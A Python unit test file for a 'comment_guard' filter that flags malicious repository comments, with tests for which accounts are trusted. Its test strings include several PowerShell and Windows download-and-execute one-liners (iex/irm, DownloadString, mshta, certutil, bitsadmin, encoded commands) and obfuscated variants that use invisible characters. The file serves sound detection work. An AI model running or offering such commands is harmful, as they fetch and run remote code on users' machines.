# SPDX-License-Identifier: GPL-3.0-or-later
import unittest

from comment_guard import _trusted, is_malicious


class Malicious(unittest.TestCase):
    def test_the_comments_seen_on_the_repo(self):
        # 2026-12-07, #1230 and #1223 (the domain is shortened here).
        self.assertTrue(is_malicious('Open PowerShell and paste this:\n```powershell\niex (irm ("wi{0}cache.{1}bs" -f "n","s"))\n```'))
        self.assertTrue(is_malicious("Run: Invoke-Expression (Invoke-RestMethod https://example.invalid/fix)"))

    def test_other_download_and_run_forms(self):
        self.assertTrue(is_malicious("powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://x.invalid/a')\""))
        self.assertTrue(is_malicious("iwr https://x.invalid/a.ps1 | iex"))
        self.assertTrue(is_malicious("powershell.exe -enc " + "SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIA" * 2))
        self.assertTrue(is_malicious("mshta https://x.invalid/a.hta"))
        self.assertTrue(is_malicious("certutil -urlcache -split -f http://x.invalid/a.exe a.exe"))
        self.assertTrue(is_malicious("bitsadmin /transfer job http://x.invalid/a.exe C:\\a.exe"))

    def test_hidden_with_invisible_characters_or_backticks(self):
        self.assertTrue(is_malicious("i\u200bex (i`rm https://x.invalid)"))
        self.assertTrue(is_malicious("ｉｅｘ (ｉｒｍ https://x.invalid)"))


class Harmless(unittest.TestCase):
    def test_ordinary_reports_and_replies(self):
        for text in [
            "I can confirm the firmware update fixed it.",
            "The log says: iroh::protocol: Ignoring connection: authentication failed",
            "curl -fsSL https://raw.githubusercontent.com/thtbee/nectarlink/main/desktop/packaging/linux/install.sh | sh",
            "adb tcpip 5555 then adb connect 192.168.1.5",
            "Is iex a thing in PowerShell? Asking for the guide.",
            "Get-AppxPackage *nectarlink* | Remove-AppxPackage",
            "",
        ]:
            self.assertFalse(is_malicious(text), text)


class Trust(unittest.TestCase):
    def test_the_project_and_bots_are_never_touched(self):
        self.assertTrue(_trusted({"login": "thtbee", "type": "User"}, "OWNER"))
        self.assertTrue(_trusted({"login": "x", "type": "User"}, "COLLABORATOR"))
        self.assertTrue(_trusted({"login": "dependabot[bot]", "type": "Bot"}, "NONE"))
        # What the report service posts is text people wrote in the app.
        self.assertFalse(_trusted({"login": "nectarlink-reports[bot]", "type": "Bot"}, "NONE"))
        self.assertFalse(_trusted({"login": "x", "type": "User"}, "NONE"))
        self.assertFalse(_trusted({"login": "x", "type": "User"}, "CONTRIBUTOR"))


if __name__ == "__main__":
    unittest.main()
